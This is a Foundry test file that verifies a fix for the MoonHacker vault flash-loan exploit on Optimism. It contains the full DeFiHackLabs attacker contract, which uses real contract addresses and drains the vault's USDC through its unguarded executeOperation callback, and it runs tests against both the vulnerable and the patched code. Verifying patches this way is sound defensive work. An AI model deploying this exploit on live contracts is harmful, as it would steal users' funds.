// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "forge-std/Test.sol";
import "../interface.sol";

// Patch verification for the MoonHacker vault exploit (Optimism, Dec 2024).
//
// The fix (patch/fix.diff): MoonHacker.executeOperation() first requires
// msg.sender == address(POOL) && initiator == address(this), so only a flash loan the
// vault itself started through the AAVE V3 Pool can drive the callback. The patched
// runtime in patch/runtime/<address>.hex is the patched source (patch/src/...) compiled
// with the on-chain contract's exact compiler settings; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2024-12-Moonhacker_exp --match-path test/Moonhacker_patch.sol -vv

interface IMusdcP {
    function borrowBalanceCurrent(address account) external returns (uint256);
    function getAccountSnapshot(address account) external returns (uint256, uint256, uint256, uint256);
    function balanceOf(address account) external view returns (uint256);
}

interface IMoonhackerP {
    function executeOperation(
        address token,
        uint256 amountBorrowed,
        uint256 premium,
        address initiator,
        bytes calldata params
    ) external returns (bool);
    function smartRedeem(address token, address mToken) external;
}

IAaveFlashloan constant AAVE_V3 = IAaveFlashloan(0x794a61358D6845594F94dc1DB02A252b5b4814aD);
IMusdcP constant MUSDC = IMusdcP(0x8E08617b0d66359D73Aa11E11017834C29155525);
IMoonhackerP constant VAULT = IMoonhackerP(0xD9B45e2c389b6Ad55dD3631AbC1de6F2D2229847);
IERC20 constant USDC_TOKEN = IERC20(0x0b2C639c533813f4Aa9D7837CAf62653d097Ff85);

/// The DeFiHackLabs attack from test/Moonhacker_exp.sol (contract Attacker), unchanged
/// apart from the contract name, so it can run against both versions.
contract MoonhackerAttacker {
    function attack() public {
        AAVE_V3.flashLoanSimple(address(this), address(USDC_TOKEN), 883_917_967_954, new bytes(0), 0);
    }

    function executeOperation(address, uint256 amount, uint256 premium, address, bytes calldata)
        external
        returns (bool)
    {
        for (uint256 i = 0; i < 4; i++) {
            redeem();
            returnFunds();
        }
        USDC_TOKEN.approve(address(AAVE_V3), amount + premium);
        return true;
    }

    function redeem() public {
        uint256 borrowBalance = MUSDC.borrowBalanceCurrent(address(VAULT));
        (, uint256 mTokenBalance,,) = MUSDC.getAccountSnapshot(address(VAULT));
        USDC_TOKEN.transfer(address(VAULT), borrowBalance);
        bytes memory encodedRedeemParams = abi.encode(uint8(1), address(MUSDC), mTokenBalance); // REDEEM
        VAULT.executeOperation(address(USDC_TOKEN), borrowBalance, 0, address(this), encodedRedeemParams);
    }

    function returnFunds() public {
        uint256 bal = USDC_TOKEN.balanceOf(address(VAULT));
        bytes memory encodedReturnParams = abi.encode(uint8(0), address(this), 0); // SUPPLY, mToken = attacker
        VAULT.executeOperation(address(USDC_TOKEN), bal, 0, address(this), encodedReturnParams);
        USDC_TOKEN.transferFrom(address(VAULT), address(this), bal);
    }

    function mint(uint256) public pure returns (uint8) {
        return 0;
    }

    function borrow(uint256) public pure returns (uint8) {
        return 0;
    }

    function getProfit() public {
        USDC_TOKEN.transfer(msg.sender, USDC_TOKEN.balanceOf(address(this)));
    }
}

contract MoonhackerPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xd9b45e2c389b6ad55dd3631abc1de6f2d2229847.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8550", 129_697_251 - 1);
        vm.label(address(USDC_TOKEN), "USDC");
        vm.label(address(MUSDC), "mUSDC");
        vm.label(address(VAULT), "MoonHacker");
        vm.label(address(AAVE_V3), "AAVE V3");
    }

    function _applyPatch() internal {
        vm.etch(address(VAULT), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _position() internal returns (uint256 mTokens, uint256 debt) {
        (, mTokens, debt,) = MUSDC.getAccountSnapshot(address(VAULT));
    }

    /// Control: on the original code the attack unwinds the vault's position and steals the USDC.
    function test_vulnerable_exploitDrainsVault() public {
        (uint256 mBefore, uint256 debtBefore) = _position();
        MoonhackerAttacker attacker = new MoonhackerAttacker();
        attacker.attack();
        attacker.getProfit();
        (uint256 mAfter,) = _position();
        emit log_named_decimal_uint("vulnerable: vault mUSDC collateral before", mBefore, 8);
        emit log_named_decimal_uint("vulnerable: vault USDC debt before", debtBefore, 6);
        emit log_named_decimal_uint("vulnerable: vault mUSDC collateral after", mAfter, 8);
        emit log_named_decimal_uint("vulnerable: attacker profit USDC", USDC_TOKEN.balanceOf(address(this)), 6);
        assertEq(mAfter, 0, "vault position unwound");
        assertGt(USDC_TOKEN.balanceOf(address(this)), 100_000e6, "attacker profits > 100k USDC");
    }

    /// Patched: the same attack reverts with "not auth"; the vault's position and USDC are untouched.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        MUSDC.borrowBalanceCurrent(address(VAULT)); // accrue first so the before/after debt reads compare equal
        (uint256 mBefore, uint256 debtBefore) = _position();
        uint256 vaultUsdcBefore = USDC_TOKEN.balanceOf(address(VAULT));

        MoonhackerAttacker attacker = new MoonhackerAttacker();
        vm.expectRevert(bytes("not auth"));
        attacker.attack();

        (uint256 mAfter, uint256 debtAfter) = _position();
        emit log_named_decimal_uint("patched: vault mUSDC collateral before", mBefore, 8);
        emit log_named_decimal_uint("patched: vault mUSDC collateral after", mAfter, 8);
        emit log_named_decimal_uint("patched: vault USDC debt after", debtAfter, 6);
        emit log_named_decimal_uint("patched: attacker USDC", USDC_TOKEN.balanceOf(address(attacker)), 6);
        assertEq(mAfter, mBefore, "collateral untouched");
        assertEq(debtAfter, debtBefore, "debt untouched");
        assertEq(USDC_TOKEN.balanceOf(address(VAULT)), vaultUsdcBefore, "vault USDC untouched");
        assertEq(USDC_TOKEN.balanceOf(address(attacker)), 0, "attacker gets nothing");
        assertEq(USDC_TOKEN.allowance(address(VAULT), address(attacker)), 0, "no approval to the attacker");
    }

    /// Patched: the guard also holds when the caller pretends to be the vault (initiator = vault)
    /// or when the AAVE Pool address calls with a foreign initiator.
    function test_patched_rejectsForgedCallbacks() public {
        _applyPatch();
        bytes memory params = abi.encode(uint8(0), address(this), uint256(0));
        vm.expectRevert(bytes("not auth"));
        VAULT.executeOperation(address(USDC_TOKEN), 1e6, 0, address(VAULT), params);

        vm.prank(address(AAVE_V3));
        vm.expectRevert(bytes("not auth"));
        VAULT.executeOperation(address(USDC_TOKEN), 1e6, 0, address(this), params);
    }

    /// Patched: the owner's own flash-loan flow still works. smartRedeem() flash-loans the debt
    /// from AAVE, the Pool calls back executeOperation (msg.sender = Pool, initiator = vault),
    /// and the vault repays Moonwell, redeems all collateral and repays AAVE plus the premium.
    function test_patched_ownerSmartRedeemStillWorks() public {
        _applyPatch();
        address owner = address(uint160(uint256(vm.load(address(VAULT), bytes32(uint256(0))))));
        uint256 debt = MUSDC.borrowBalanceCurrent(address(VAULT));
        (uint256 mBefore,) = _position();
        uint256 usdcBefore = USDC_TOKEN.balanceOf(address(VAULT));
        assertGt(mBefore, 0);
        assertGt(debt, 0);

        vm.prank(owner);
        VAULT.smartRedeem(address(USDC_TOKEN), address(MUSDC));

        (uint256 mAfter, uint256 debtAfter) = _position();
        uint256 gained = USDC_TOKEN.balanceOf(address(VAULT)) - usdcBefore;
        emit log_named_decimal_uint("owner flow: debt repaid USDC", debt, 6);
        emit log_named_decimal_uint("owner flow: vault USDC gained (collateral - debt - AAVE premium)", gained, 6);
        assertEq(mAfter, 0, "all collateral redeemed");
        assertEq(debtAfter, 0, "Moonwell debt repaid");
        assertGt(gained, 100_000e6, "vault keeps the net equity");
    }
}
